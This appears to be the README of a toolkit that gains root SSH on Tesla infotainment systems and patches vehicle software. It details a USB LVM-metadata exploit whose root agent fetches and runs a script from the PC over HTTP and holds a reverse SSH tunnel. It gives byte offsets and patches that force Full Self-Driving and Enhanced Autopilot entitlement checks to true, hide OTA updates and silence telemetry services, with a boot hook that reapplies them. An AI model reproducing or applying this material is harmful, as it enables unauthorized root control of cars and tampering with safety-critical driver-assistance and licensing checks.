B 区库补丁组（`car_patch.py` + `tesla_groups.py`）共六组二进制补丁（vent / theater / drivemodes / otahide / summon / fsd），全部改同一份 `/home/tesla/car-menu/libGUI.patch` 副本（另改 `libQtCarVAPI.patch`、`libQtCarUtils.patch`），所以做成了**共享副本 + 可组合补丁组**：每组只动自己的字节，回滚一组不会连带回滚其他组；组状态从副本目标字节回读判定（on / off / staged / partial），副本没人用时才卸载并删除。`noelon` 组走纯 shell 分支：把 17 个后台服务的 `run` 用 sleep 桩 bind-mount 覆盖，并把 odin 三个网络脚本改名（sed）。
`fsd` 组移植自上游 [ZZctines/tesla-infoz-fsd-control](https://github.com/ZZctines/tesla-infoz-fsd-control)：`VehicleUtils` / `DasUtils` 共 12 个 FSD 判定恒 true（GUI + VAPI 各 12 处、共 24 处，全部 `b0 01 c3 90 90`），偏移逐条与上游 `patches.txt` 的 od 期望核对一致，与其余五组偏移无冲突。
C 区 SR 显示增强（`sr_enhance.py` + `lane_smooth_data.py`）：**在车机上原地构建**，不搬 155 MB 资源包——只回传 ELF 头 8 KB 算段表布局、zip 中央目录 + 4 个目标条目（shader ~2 KB、三份 `m3_*_colors.tres` 各几百 B），本机改完把字节 `dd` 回车机上的 `/home/tesla/car-menu/libApVizGodot.new` / `ap_visualization.new`（28 处库补丁 + 段表/代码页 + zip 条目）。**构建全程 `apviz` 照常跑，只在最后换挂载时停 2 秒**（老版本在开头就 `sv stop apviz` 去 scp 310 MB，macOS OpenSSH 10 的 scp 默认走 SFTP 子系统而车机 sshd 没有 → 挂死在 900 s 超时，且十几分钟里 SR 画面全空、车模消失）。启用前校验副本尺寸（`2,627,856 B`）与 6 处关键字节（与上游 README 一致），失败自动把 `apviz` 拉回。`weights` hook 保留 `498bbf08070000`（reload scene 调用）不 NOP —— 之前把它一起 NOP 掉会让 `start_frame` 崩溃、车模消失。补丁副本统一放在 `/home/tesla/car-menu`（A/B/C 共用），避免 `/var` 只有 237.9MB 被副本占满后导致 `btd` 等系统服务写配置报 `ENOSPC`、蓝牙不可用。

**持久副本跨固件 OTA 校验与旧路径清理**：`/home` 重启保留，副本在固件 OTA 后仍会留在 `/home/tesla/car-menu`，所以 `orig_meta.json` 记录每个原厂库的 `size:mtime` 指纹；目标库未挂载且副本指纹与当前 `/usr` 原厂库不符（或没有记录）时，自动删除陈旧的 `lib*.patch` / `layout.json` / `gui_guard.json` / `noflash.off` 并按当前原厂库重建，构建识别在未挂载时也以原厂库尺寸为准（避免旧固件 `.so` 被挂到新固件上导致 QtCar 崩溃）。同时自动清理旧版本遗留的 `/var/car-menu`：先卸载来自该路径的挂载层（`umount` 失败 `-l` 兜底），无残留后删目录，释放 `/var` 空间并避免「写新副本、内核仍挂旧副本」错位。一键恢复把整轮 QtCar 补丁的 `sv restart` 合并为一次（只按实际成功写入/挂载的模块动态收集受影响服务），`noelon` 放在 A 区（`mcu`/`live`）之后避免污染 `/tmp/hl_run.orig` 备份；模型注册（`register.sh`）导致 QtCar 重启后自动补跑一次标志/开关刷新。

**开机自动重挂（`boot_restore.py`）**：车机重启会清掉所有 `bind-mount`，但 `/home` 里的补丁副本与 `.trs_state.json` 还在。`boot_restore.py --install` 把安装时采集的原厂文件 SHA-256 写进 `/home/tesla/car-menu/boot_restore.sh` 并以 `setsid` 后台异步钩子挂到 `/home/tesla/fixip.sh`（EAP 自启块之前，PID 锁防重入且 `eap-keepalive.sh` 在 `boot_restore.pid` 存活期间自动等待，彻底避免与 `summon` 挂载竞态）；脚本和 `fixip.sh` 统一迁入 `/sys/fs/cgroup/cpuset/low_prio_ui`（`cpus=0,2-3`），避开 `audiod` 与声卡 `irq/25` 独占的 CPU 1，降低音频 RT 限流风险。开机先安全关闭 `xpin`（若存在）并比对当前 `/usr` 原件 SHA-256，不匹配（OTA 换固件）即跳过对应副本且零重启；仅对本轮实际新挂成功的模块重启对应服务，随后重建录像标志 / `sdv` 开关 / 全屏展开、安全重置并拉起 EAP 以及自动启动 AllPlay；`mcu_mod.py` 也会把 `/tmp/QtCarServer.patched` 与 `hermes-livestream` run 副本同步持久化到 `/home/tesla/car-menu/`。

C 区还有**路口鸟瞰**（上游 `junction_camera.py`）：左右车道数之和 ≥ 门限（`--side` 2 / 3，0 关）且停止线距离 0~25 m 时，自动切 SR 鸟瞰视角（camera pose 0x13），并绕开 3 s 视角锁定。实现固化在 `lane_smooth_data.py`（运行时不再需要 keystone）：原构建使用上游 129 B 决策块（`0x141b10`）+ `0x142992` / `0x14193b` 两处跳板；`2026.26.200.11 fsd-cn` 使用纯 SSE2 尾桩（`0x2624a0`，245 B，产物 `2,499,989 B`）+ `0x140b22` / `0x13fb22` 两处跳板（保留原厂 `UICarModel` 掩码 `0x109` 校验，覆盖 Model 3 / Y / Cybertruck；不碰 `xmm0` / `mPose+2`；PT_LOAD[5] BSS 尾 `0x259ce0` 扩展 16 B 存防抖状态：连续 6 帧满足才切入、进入后连续 15 帧不满足才退出，离开行驶态立即复位）；`--side` 只改代码块里那一个立即数字节。启用前先回读对应原版相机区（原构建 `0x140540..0x141caf`，`fsd-cn` `0x13e765..0x13fb55`）比对基线哈希，不符即中止、不动任何字节；关键字节自检 6 → 10 处。

> 两组都**只在固件 `2026.26.200.11` 上验证过**；换固件前先在真机用「读取现状」比对哈希，不要盲点启用。

### macOS

需要 Xcode Command Line Tools（`swiftc` + `xcrun`）。

```sh
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./build.sh          # 编译 SwiftUI → 拷脚本 → 装 _vendor → Info.plist + 图标 → ad-hoc 签名
open app/RootSSH.app
```

`build.sh` 里的 `-target arm64-apple-macosx26.0` 按需改成本机架构与部署版本。

---

## 300.12 LVM 触发链实现细节

**镜像由 `lvm_usb.py --build` 生成，blob 与代理分两段写入。** `lvm/B_66030_blob.bin`（10752 B，sha256 `2c04da1726c033708702cd8fe850fc7c1171e9297fbb23ef117185b49777122c`）是原 kit 的 `B_66030_agent.img.gz` 前 10752 字节（LBA 0 的 `/bin/sh` 加载器 + LVM2 元数据，后面全是 0）；`lvm/ssh_agent.sh` 是 LBA 131072 的 root 代理模板，生成时把 `REV_HOSTS="..."` / `REV_PORT="..."` 替换成当前网卡 IP。代理**受 8192 字节硬上限**（加载器只 `dd skip=131072 count=16`），`render_agent()` 超长时从 `REV_HOSTS` 尾部逐个丢 IP 直到塞得下（模板本身 7059 B，留给 hosts 约 1133 B，约 55 个 IPv4）。

**Atom 芯片的 blob 是运行时算的**（`retune_blob`）：从 AMD 原厂 blob 复制一份，把 VG 元数据文本里 `stripes` 数组下标 49/55/59/61 的十进制 extent 换成 `PE_ATOM`（位数必须与原值相同，原地替换），再重算 `mda_header` 的两处 CRC（`raw_locn[0].crc` 是文本的 crc、`mda_header.crc` 是 header 前 4 字节之外 508 字节的 crc，算法都是 LVM2 的 `crc32(初值 0xf597a6cf 且终值取反)`，等价于 `zlib.crc32(data, 0xf597a6cf ^ 0xffffffff) ^ 0xffffffff`）。Atom blob 的 sha256 是 `5ea143f9b3ea60c5cdd25c66beaa4e2100bbf46bb337037cbd25649452775e2e`。`retune_blob` 拒绝非 AMD 原厂值的基线（防止对已调参的 blob 二次调参）和位数不同的新值。

**代理脚本对原 kit 的两处改动**（都是 200.x 版本已验证过的坑）：
1. **cgroup 迁移块**：LVM pvscan 由 udev 拉起，代理及其所有子进程（sshd / revwatch）会继承 udev 的 200 MiB 内存 cgroup（200.11 上实测 oom_kill 几十次、隧道随机掉线）。代理开头加 `echo $$ > /sys/fs/cgroup/memory/apps/cgroup.procs`，子进程随之进入 1000 MiB 的 apps。
2. **拉 `/home/tesla/fixip.sh`**：代理末尾用 `curl`（兜底 `wget`）从 `REV_HOSTS` 拉 `http://<PC>:8000/fixip.sh` 存到 `/home/tesla/fixip.sh`；仅当车机自带 `/var/etc/ssh/ssh_host_ed25519_key`（固件主机密钥）存在时才 `sh fixip.sh`（否则它的 `sshd_tesla.conf` 会覆盖代理自建的 fallback 主机密钥配置）。`eap_mod.py` 的 EAP 开机自启钩子改的就是这个文件（`fixip.sh` 里 `revwatch.sh` 检测到 `/tmp/revwatch.pid` 已活会立即退出，不冲突）。

**revwatch 的 `@HOSTS@` / `@PORT@` 用 `sed -i.bak -e` 替换**：原 kit 是 `sed -i -e`，GNU sed 没问题，但 BSD/macOS 的 `sed -i` 会把 `-e` 当备份后缀、占位符原样留在文件里（`HOSTS="@HOSTS@"` 卡死等）。`-i.bak` + `rm -f *.bak` 双平台通用（车机 busybox sed 也支持 `-i.bak`）。

**整盘写与 `--inspect` 判断**：整盘 128 MiB 分 4 MiB 块顺序写（部分 USB 桥一次写整盘会短写），写完关句柄重新打开回读校验「LBA 0..20 blob + LBA 131072 起代理」两块；`--inspect` 读同样两块判 `is_lvm_boot`（sha256 比对）与 `has_agent`，并解出当前镜像里的 `REV_HOSTS`。车机加载器每次启动会 `printf L | dd of=$D bs=512 seek=131329`，所以**写完盘后 LBA 131329 那 1 字节是「是否已被车机跑过」的标记**（`0x4C`，`--inspect` 的 `ran` 字段与 `LvmDisk.Inspect` 都会报）。

**车机没反应的诊断：`esp32/` 里有一块 ESP32-S3 的无线 gadget**（USB 大容量存储 + Wi-Fi AP + HTTP 遥测）。它用同一份 blob 在 RAM 里造 128 MiB 虚拟盘，能区分「`pvscan` 根本没读（枚举/udev 问题）」和「读了 MDA 但越界写没命中（pe 调参问题）」，见 [esp32/README.md](esp32/README.md)。两份 blob 头（`usb_blob_amd.h` / `usb_blob_atom.h`）由 `lvm_usb.py --emit-esp32-headers` 生成，sketch 顶部 `#define G_CHIP_ATOM 1` 切芯片；遥测里的 `ran` 就是上面那个 LBA 131329 的 `'L'`。

**U 盘容量**：镜像按 128 MiB 构造（262144×512 B），但实测在 3.75 GB 普通 U 盘上照样触发（车机枚举到的设备名可能是 `/dev/sdb`，代理里 `D="${D:-/dev/sda}"; [ -b "$D" ] || D=/dev/sda` 已兼容回退）。小于 128 MiB 的盘直接拒写。

**车机会拦入站 2222**（实测电脑主动连车机 2222 超时），所以 300.12 也必须走**反向隧道**——`REV_HOSTS` 必须填对 PC 的 IP；管理台/本程序连的始终是 `127.0.0.1:2200`。

---

### AMD 2026.26.300.12 的 EAP 适配

EAP 的 `VAPI_autopilot=Enhanced` 在 AMD 300.12 上会触发 `CarConfigChangeProcessRestarter`：QtCar 重启、配置回落 Basic，再写再重启。`eap_mod.py` 会按精确 SHA-256 识别本机 `libQtCarUtils.so.1.0.0`，把导出符号 `CarConfigChangeProcessRestarter::restartProcess()` 入口改成 `ret` 后 bind-mount；随后先停 QtCar/QtCarVehicle、写 EAP 配置、再启动 UI，避免 UI 读取旧配置。回滚会卸载该库补丁并恢复 xpin。

- AMD30012 原库 SHA-256：`0f23fb29509982e93ddf5154e62deef08fbb36fe612ca1d5972e29c869e6d849`
- 补丁后 SHA-256：`677d92e1b98523e7076478f5a71621f867171877a432b98a476e2fa6ad6d1fa1`
- 文件偏移：`0x47caa0`（符号 VMA `0x47daa0`），首字节 `41` 改为 `c3`
- 只对上述哈希生效；其他构建会跳过补丁，不会盲改。

## 实现细节与已知坑

**U 盘写入位置是 `总扇区数 - 2`，不是最后一个扇区。** Windows 版 `UsbDisk.PayloadOffset()` 按 `(设备长度 / 512 - 2) * 512` 算偏移，再对齐到真实扇区边界；macOS 版 `usbdisk.py` 同理。写错位置车机读不到，且**不会报错**。注意界面显示的 LBA 取自 `IOCTL_DISK_GET_LENGTH_INFO`，不是 WMI 的 `Win32_DiskDrive.Size` —— 后者在虚标容量的 U 盘上会和真实值差出几 MB。

**`catalog.tsv` 必须显式按 UTF-8 读。** Windows 上 Python 子进程 stdout 默认是 ANSI(CP936)，中文会变成 `????`。修法：`car_config.py` 开头 `os.name == "nt"` 时对 `sys.stdout/stderr` 调 `reconfigure(encoding="utf-8")`，`Backend.RunPython` 同时设 `PYTHONUTF8=1` / `PYTHONIOENCODING=utf-8`，读文件用 `Encoding.UTF8`。

**部署必须整体复制目录。** 只拷 `exe + dll` 会因缺 `System.Security.Principal.Windows.dll` 抛 `FileNotFoundException` 后静默退出。用 `xcopy publish C:\TeslaRootSSH\ /E /I /Y /Q`。

**反向 SSH 的端口转发必须显式放行。** asyncssh 的 `SSHServer.server_requested()` 决定是否接受 `ssh -R`；不实现则车机 `ssh -R` 静默失败、`revwatch` 无限重试。本项目的放行条件是 `listen_host ∈ {127.0.0.1, localhost, ::1}` 且 `listen_port ∈ {2200, 2201}`。

**4K 逻辑扇区盘已处理（双平台）。** Windows 版 `UsbDisk.Write()` 先查 `IOCTL_DISK_GET_DRIVE_GEOMETRY_EX` 拿真实逻辑扇区大小；macOS 版 `usbdisk.disk_info()` 从 `diskutil info -plist` 取 `DeviceBlockSize`。两者都「读整块 → 改尾部 512 字节 → 写整块」，4Kn 盘也能写。Windows 写入用 `FILE_FLAG_WRITE_THROUGH`，两平台校验时都**关闭句柄重新打开再读**，绕开写缓存。失败信息带 Win32 错误码的中文说明（写保护 / 4Kn 参数错误 / 设备被占用 / 容量虚标）或首个不一致字节位置，不再统一报成「回读校验失败」。界面与日志统一按实测逻辑块显示目标 LBA、逻辑块总数、块长与块内偏移（不再把 512B 单位的总扇区数直接当成逻辑 LBA；Windows 也以 ioctl 几何为准而不是 WMI 估算值）。

**「只写末尾扇区」不等于「保留文件」。** 普通 U 盘的分区/文件系统可能覆盖到 N-2 扇区（GPT 盘的 N-2 往往正落在备份 GPT 分区表区域），直接按容量定位无法证明该区间空闲。现在三端都会严格只读解析 MBR/GPT：MBR 分区起始/块数按设备逻辑块计算（4Kn 盘不再误乘 512），保护分区长度也按逻辑块核对；目标 N-2 仍保持独立的 512 字节偏移语义再对齐到逻辑块。校验状态位、表项完整性、分区交叠、越界、GPT 磁盘 GUID、主/备头与分区项 CRC（含主/备 GUID、CRC、分区项一致）与无溢出范围；即使 MBR 保护分区类型被改坏，只要主/备 GPT 头仍在也判为冲突/未知；普通 MBR 也必须完整读取 LBA 1 与末块来探测 GPT，任一探测块短读/失败即判布局未知/禁止变更，绝不当作「无 GPT 签名」。任何矛盾、越界、残缺、CRC/GUID 错误一律归为未知。写入分为三态：布局无效/GPT 探测或目标块整块读失败/GPT 冲突/目标落在 GPT 元数据区域为禁止（即使明确确认也拒绝；本版本不提供覆盖 GPT 元数据的写入或恢复路径，请换用 MBR/非 GPT 专用盘），有效布局且目标块整块可读但目标落在普通分区或目标块已有数据为已占用（明确确认专用盘后可继续），其余为空闲。只有有效 MBR/GPT 明确显示目标区间位于所有分区与分区表元数据之外且目标块当前为空时才判定可证明空闲（注意 `make_image` 生成的镜像已把载荷写进目标块，不是空白目标块例子）。CLI 默认拒绝写入（mac 需显式 `--force-dedicated`），GUI 在写入/恢复前弹出明确确认框，macOS 在确认前先用无提权预检阻止 GPT 等禁止布局；界面与 README 已撤下「保留文件」保证。

**备份格式 v6（双平台一致，仅保留唯一原始备份）与恢复校验。** 写盘前把原扇区备份为 `TRSBAK6\n + JSON 头 + 整块原扇区`（`*.bak`；旧版 `TRSBAK2 / trs-bak-2`、`TRSBAK3 / trs-bak-3`、`TRSBAK4 / trs-bak-4`、`TRSBAK5 / trs-bak-5` 以及裸 `.bak` 一律不兼容，不做迁移）。本版保持单原件、无快照链/记录链与两阶段状态机；每份备份就是一份原始备份。头部记录强制可靠的规范化稳定标识 `identity_key`（macOS 为规范化 UUID：去连字符/小写，拒绝占位值；Windows 为规范化序列号：去空白/连字符/下划线并小写，拒绝空/占位/重复）、组合 `media_id`、`media_name`、容量、块长、LBA/扇区偏移、严格时间戳、原块 SHA-256、`layout_sha256`、`post_sha256`、`payload_sha256`，以及覆盖全部头部元数据的 `header_sha256`。归属判定只用规范化稳定标识（头部完整性通过后稳定标识不同才视为其他盘）；几何与名称分别核对，同稳定标识但名称/几何不符归为 uncertain 并要求人工核对（macOS 无 MediaName/IORegistryEntryName 时备份名称留空，名称缺失时名称不作为校验条件，仅保留强身份 identity_key 与几何校验；显示名 diskN 不写入备份名称）；`media_id` 等头部任一字段被改坏会触发头部完整性失败并归为 uncertain，绝不误判为其他盘或 none。缺少 UUID/序列号、占位标识或同一外接盘列表中标识重复时不再列出/拒绝写入恢复，刷新时清空弱身份选择。备份必须原子发布并完整回读（含完整头和头部完整性）校验通过才允许修改原盘；改盘失败时用这份唯一的原始备份回退。**旧版备份处理：** 扫描到任何旧版本（v2/v3/v4/v5）或裸 `.bak` 只记录路径，不当作候选、不计入已有备份、不参与自动恢复、不自动删除或改写；若存在唯一合格 v6 与旧件共存，则正常使用 v6 恢复并在结果中提示旧文件路径；若没有合格 v6 候选则拒绝并列出发现的旧文件路径，提示保留旧件、人工核对（重新制作备份只能备份当前盘面、无法找回历史内容）；制作新备份可正常进行并在结果中提示旧文件路径，旧件不自动删除或改写。显式 `--bak` 与自动恢复都只接受当前 v6：显式 `--bak` 必须是当前 v6 且通过强身份/几何/布局/摘要校验；自动恢复只在唯一 v6 候选且全部校验通过时进行（旧件不参与候选）。**同一磁盘（按可靠介质标识与几何识别，不按布局静默当首次）已有有效原始备份时，再次制作默认拒绝**并提示「该盘已有原始备份，请先恢复或确认用途；覆盖原始备份需显式 `--overwrite-backup` / 界面明确确认（未修改原盘）」；布局已变化时单列为需要人工核对，不会因 layout 不同被当作 0 份而新增 `.bak`。只有显式 `overwrite_backup` 且绑定当时状态、候选与实测布局（mac `--overwrite-backup --overwrite-candidate TOKEN --overwrite-state STATE --overwrite-layout LAYOUT`、Windows 界面再次确认当前候选/状态/布局）才允许覆盖；覆盖保存的新原始备份是**本次操作前的盘面状态**，并把旧原件归档为 `<name>.bak.old`（冲突则 `.old.N`），`.old*` 不匹配 `*.bak` 自动扫描，不参与自动恢复——若前一次制作后尚未恢复就再次覆盖，之后自动恢复只会回到上一次制作后的盘面，需要更早盘面只能人工使用 `.old`。归档只在最终写前复检通过、即将落盘时进行；确定未写或已回退成功时删除新备份并还原原活动备份，盘面状态未知时保留新备份与归档旧备份并明确提示人工核对及归档路径。存在多份匹配旧备份或备份目录无法完整扫描（不可枚举/单份不可读/损坏候选）时拒绝覆盖并要求人工核对，绝不静默当首次制作。**自动恢复只在能唯一确定一份可信原始备份时进行**：先完整扫描、按介质与几何确定唯一候选（无法排除同盘不可读或损坏候选、0 份或多份都停止；确定为其他盘的有效备份不影响），再校验布局、写前盘面与摘要；任何不确定都拒绝并提示「无法自动确定备份，请人工核对」，绝不按时间、随机数或内容特征猜测；显式 `--bak` 也要强身份、几何、布局与摘要校验。目标区落在 GPT 元数据区域的备份与旧版 v2/v3/v4/v5 及裸 .bak 一律拒绝（本版本没有受支持的 GPT 元数据备份生成/恢复路径）；盘面已是原文时直接返回不写；正常恢复仅替换目标 512 字节区并整块回读验证。设备级共享锁（macOS `/tmp/tesla-rootssh-locks`、Windows ProgramData）覆盖复核/选择/变更/验证/回退全程，跨用户/HOME 互斥，锁内始终以首次身份为基准逐项比对，变化即结束（禁止改用新目标）；关联卷查询之后、卸载命令之前再做最终身份/唯一性核对；写入/恢复在真正落盘前再次核对句柄身份、布局与整块内容未被外部修改；发布禁止覆盖已有文件，只清理本次创建的文件。写入/验证/回退每次都在卸载前后、打开/重开时核对实际句柄身份与几何，并复核布局/目标块。**安全回退**：Windows 打开优先请求拒绝其它写者，仅共享冲突（Win32 32/33）才退回读写共享，其它错误直接失败；两平台回退写回前都重新核对身份/唯一性、布局与当前整块——当前已是原文则无需写入；当前恰为本次操作的确切写后块且布局未变才整块写回原文；否则（可能被外部修改）禁止自动整块回写并明确报告未执行。回退结果区分「写回前拒绝（未执行）」「已写回但无法验证」「回读一致」。`make_usb.py --restore` 必须带 `--yes`，失败时输出 `ok=false` JSON 且退出码为 1（`--inspect/--diag` 同样统一 JSON 与失败退出码；`--info` 输出数组）；旧的 `usbdisk.py --device` 无保护整盘镜像写入入口已停用，真实写盘统一走 `make_usb.py --device ... --yes [--force-dedicated]`，覆盖需按两步确认协议传 `--overwrite-backup --overwrite-candidate TOKEN --overwrite-state STATE --overwrite-layout LAYOUT`。

**无提权预检、共享目录权限与确认绑定。** `make_usb.py --preflight DEV` 不提升权限、不创建备份目录，只基于 `diskutil info`（设备属性/`Content`）与只读备份目录扫描判断，不读取原始盘面、不校验分区 CRC/GUID 与目标是否空闲，也不替代实际写入/恢复时的原始盘面严格校验；它只对明确支持的非 GPT 有效 MBR 布局（`Content` 归一为 `FDisk_partition_scheme` / `MBR_partition_scheme`）返回 `ok=true`、`forbidden=false`，空值、`Apple_partition_scheme`、`GUID_partition_scheme` 或任何未知/异常结果一律返回 `forbidden=true` 并在确认框前阻止。备份目录在 macOS 统一使用系统级路径 `/Library/Application Support/TeslaRootSSH/backups`，但**仅属主可读写**（目录 0700、原件与归档 0600，不放宽既有父目录权限；权限设置或校验失败会明确报错）。普通用户预检只读扫描；先检查布局，仅共享备份目录真实权限拒绝（EACCES/EPERM）时返回 `backup_state=needs_elevated_check`（不误报无备份、不抛异常），由实际提权写入身份复核、收紧权限并以 `needs_overwrite_confirmation` 返回当时状态/候选/实测布局；其它目录错误返回 `forbidden=true` 的 `dir_error` 并中止；真正不存在才视为 none。预检返回 `backup_state`、`has_backup`、`needs_overwrite_confirmation`、`backup_candidate`、`legacy_backup_files`；目录枚举/候选异常返回结构化 `forbidden=true` JSON。实际提权写入/恢复会在扫描前独立把本工具已有目录收紧到 0700、已有原件/归档收紧到 0600，无法收紧时列出对象并中止。**确认绑定具体候选、状态与实测布局：** Swift/Windows 不再把预检布尔值直接当作覆盖授权；实际写入身份首次发现需要覆盖时返回当时 `backup_state`（`needs_confirm` / `layout_changed`）、`backup_candidate` 与当前实测布局 `backup_layout_sha256`，UI 明确显示并确认后携带 `--overwrite-backup --overwrite-candidate TOKEN --overwrite-state STATE --overwrite-layout LAYOUT`（Windows 对应参数）重试；实际写入会核对仍存在唯一候选且候选/状态/布局全部一致，若布局再次变化或候选更换则再次返回新值要求重新确认，若候选消失则直接停止不再落入首次写入，取消即停止；确认框说明新备份保存本次操作前状态、旧备份归档 `.old` 且不自动恢复。Swift 端严格检查退出码为 0 且 `ok`/`forbidden` 均为严格布尔字段，缺失或非法均视为未知并阻止。

**SSH 三套密钥只读校验与缺失创建（对齐上游 v1.0.4，但按本地安全要求只读校验、不改动已有密钥）。** 生成 `fixip.sh` 前及反向 SSH 服务启动前都会调用 `ssh_keys.ensure_keys`：只读复制私钥到临时 0600 文件后用 `ssh-keygen -y` 导出公钥材料（只比较算法+base64、忽略注释）与 `.pub` 比较并按文件 mtime/size 缓存，不改动原有私钥/公钥的内容或权限。与上游 `d7e092b` 原版「不匹配就删除重建」不同，本工具只读校验，不会自动替换/覆盖/删除任何已有密钥文件：校验四态 `ok / mismatch / incomplete_pub / uncertain`；文件属性或读取失败、`ssh-keygen` 超时/非零/工具异常、解码失败等不确定情况一律停止、保留原文件并返回明确错误；不匹配、已有公钥内容无效、缺私钥只剩公钥等情况同样报错停止并提示用户自行备份/删除或核对后重试，不自动改任何文件。只有私钥和公钥都不存在时才生成新密钥对，只有私钥存在且有效但 `.pub` 缺失时才新建 `.pub`；新文件用 `os.open(..., O_EXCL, 0o600)` 独占创建（创建瞬间即为 0600，写入后先校验再继续），绝不覆盖已存在文件。`ssh-keygen` 不可用且私/公钥都存在时跳过校验不报错。`fixip.template.sh` 只保留 `__TESLA_AUTH_PUBKEY__` / `__REV_PRIVATE_KEY__` 占位符，由 `make_fixip.py` 注入当前配对密钥；Windows 启动后台服务时按当前网卡 IP/MAC 运行 `make_fixip.py`。

**隧道探测错误原因（对齐上游 v1.0.4）。** `car_config.py --tunnel-status` 先检查 `127.0.0.1:2200` 是否监听，再通过 SSH `echo __OK__` 探测；未监听、`Permission denied (publickey)`（提示重新制作 U 盘并确认使用当前目录 `id_tesla`）、其它 SSH 错误最后一行都会记录在 `error` 字段，macOS/Windows 状态栏显示为 `车机隧道 2200：未连接（具体原因）`。

**macOS 提权写盘走 AppleScript，引号必须用双引号。** `main.swift` 里 `do shell script <script> with administrator privileges` 的脚本串要用 `Backend.osaq()`（AppleScript 双引号字面量，转义 `\` 与 `"`），不能用 `Backend.q()`（shell 单引号）。后者在 AppleScript 里不是字符串定界符，会报 `syntax error: ... 却找到未知的记号 (-2741)`，界面上就显示成「❌ 制作失败」。

**多网卡时建议精确指定 IP。** 自动探测会把 VPN / Parallels / 各类虚拟网卡的私有 IP 都写进触发命令，车机会逐个 `curl`（每个 3 秒超时）。用 `--ips`（mac）或直接在 ①页选网卡（Windows）只写「车机同网段那台 PC 的 IP」，既快又稳。

---

## 常见问题

**Q：状态一直显示「车机隧道 2200：未连接」？**
先看状态后面的具体原因：未监听会提示 `127.0.0.1:2200 未监听`；若提示「隧道已通但车机拒绝 root 公钥」，说明车机 `authorized_keys` 里的 `id_tesla` 与本机当前密钥不配对，请重新「一键制作 U 盘」并插拔触发，且确认 SSH 使用本程序当前目录的 `ssh/id_tesla`。其它情况检查电脑和车机是否在同一可互通的 Wi-Fi；车机侧 `cat /home/tesla/revwatch.log` 看它试了哪些 IP；确认防火墙放行了 HTTP / 2222 端口。

**Q：`ssh -p 2200` 只有 `Warning: Permanently added '[127.0.0.1]:2200'`？**
这行是**主机密钥**提示（命令带 `StrictHostKeyChecking=no`），不是登录公钥不匹配；随后若出现 `Permission denied (publickey)` 才是车机不认 `id_tesla`。请确认使用当前程序目录的 `id_tesla`，不要混用旧副本；然后重新「一键制作 U 盘」并插拔触发，让车机更新 `/home/tesla/.ssh/authorized_keys`。可在本机用 `ssh-keygen -y -f <id_tesla>` 与 `ssh-keygen -lf <id_tesla>.pub` 核对密钥配对（程序启动生成 `fixip.sh` / 反向 SSH 服务时也会只读校验；不匹配/无效会报错并保留原文件，仅缺失私/公钥或缺失 `.pub` 时创建，不会自动覆盖已有密钥）。

**Q：换了 Wi-Fi 之后就不通了？**
需要重新制作 U 盘 —— 触发命令里写死了当时的 PC IP。落地过一次后也可以用「只启动 SSH 通道」+ 车机侧手动 `sh /home/tesla/fixip.sh`（新 IP 会被 `netinfo` 重新填进 `fixip.sh`）。

**Q：U 盘里的文件会不会被清空？**
**200.x 的 `REMOVE_CMD` 链**：不能保证保留文件。程序只写末尾 N-2 那一个 512 字节扇区，但普通 U 盘的分区/文件系统可能覆盖到该位置，写入可能破坏文件内容或分区元数据（GPT 盘的 N-2 往往正落在备份 GPT 分区表区域，新写入和恢复均直接拒绝覆盖 GPT 元数据）。所以界面会要求明确确认只使用专用空盘（macOS 在确认前先用无提权预检阻止 GPT 等禁止布局，但预检不替代实际写入校验）；CLI 在无法证明目标扇区空闲时默认拒绝（mac 需 `--force-dedicated` 明确确认）。写入前会按带强制可靠介质标识（合法 UUID/序列号，拒绝占位与重复）、容量/块长/位置/布局/写后/载荷与严格时间的 v6（TRSBAK6，含 identity_key/header_sha256）格式保存唯一原始备份，原子发布并完整回读校验通过才改盘；同盘已有原始备份默认拒绝，显式确认覆盖（绑定当时候选/状态）时新备份保存的是本次操作前的盘面状态，旧备份归档为 `.old` 且不参与自动恢复（若前次尚未恢复，之后自动恢复只会回到上次制作后的盘面）；旧版（v2/v3/v4/v5 或裸 `.bak`）不参与候选/已有备份计数，发现时列出路径并提示用原盘重新制作，不自动删除或改写。「恢复 U 盘原扇区」只接受强身份且与当前盘介质标识/几何/布局/摘要完全匹配的唯一原始备份（拒绝旧版 v2/v3/v4/v5 及裸 `.bak`、残缺、GPT 元数据布局、弱身份或身份不符的备份；同盘不可读/损坏候选、找不到或 0/多份匹配时都提示「无法自动确定备份，请人工核对」，不按时间/随机数/内容猜测），恢复前核对写前布局与盘面摘要，只替换目标区，已是原文直接返回不写，写入/验证/回退状态分开报告（安全回退在外部改动或布局变化时禁止整块回写并报告未执行；确定未写或回退成功会还原原活动备份，状态未知保留新备份与归档旧备份并提示人工核对及路径），整块回读一致才显示成功。
**300.12 的 LVM 链会清空 U 盘** —— 整盘写 128 MiB 镜像（读不出文件系统，需要重新格式化才能当普通 U 盘用）；所以它是单独一个按钮、写前弹确认，请用专用盘。

**Q：300.12 车机该点哪个按钮？200.11 呢？**
看车机「软件 → 版本号」：**2026.26.300.12 → ①页 2b 区「制作 300.12 LVM 触发盘（整盘写）」**（会清空该 U 盘；芯片选 AMD 或 Atom，代理默认 SSH 反连，想免网络验证就选扇区邮箱）；**2026.26.200.11 及以下 → 2 区 + 3 区「一键制作 U 盘并启动 SSH」**（只写末扇区，不清盘）。
同一支 U 盘不能两用：整盘写 128 MiB 会把末扇区的 `REMOVE_CMD` 载荷冲掉，而反过来 200.11 盘上也没有能被 `blkid` 认成 `LVM2_member` 的 LBA0。不确定固件就先在 300.12 的 2b 区选「扇区邮箱」盘（不动 PC 服务、插车 10 秒拔回来看 `--inspect` / 「LVM 盘检查」输出区有没有 `uid=0(root)`）来确认。

**Q：macOS 上 300.12 写盘报「读不到设备几何信息（/dev/disk4）（进程 euid=0）」？**
这不是权限问题（euid=0 说明提权成功），而是几何信息那一步没读到容量——旧版 `DiskWriter.geometry()` 只走 `open(/dev/diskN)+DKIOC ioctl` 一条路，盘被占 / 盘号变了 / open 被拒就整句失败。v1.1.10 起依次试三条路并把 errno 带出来：① `open` 双节点（`/dev/rdiskN` 与 `/dev/diskN`）+ `DKIOCGETBLOCKSIZE/BLOCKCOUNT`；② **IOKit 直接读 IOMedia 的 `Size`/`BlockSize`（不 open 设备节点，TCC 拒了 open 也能拿到容量）**；③ `diskutil info -plist`（`TotalSize`/`DeviceBlockSize`）。三路全挂才报错，并给出「节点在不在 / 是不是整盘 / 是不是分区或合成 APFS 容器 / 要不要刷新 U 盘」的排查文本。
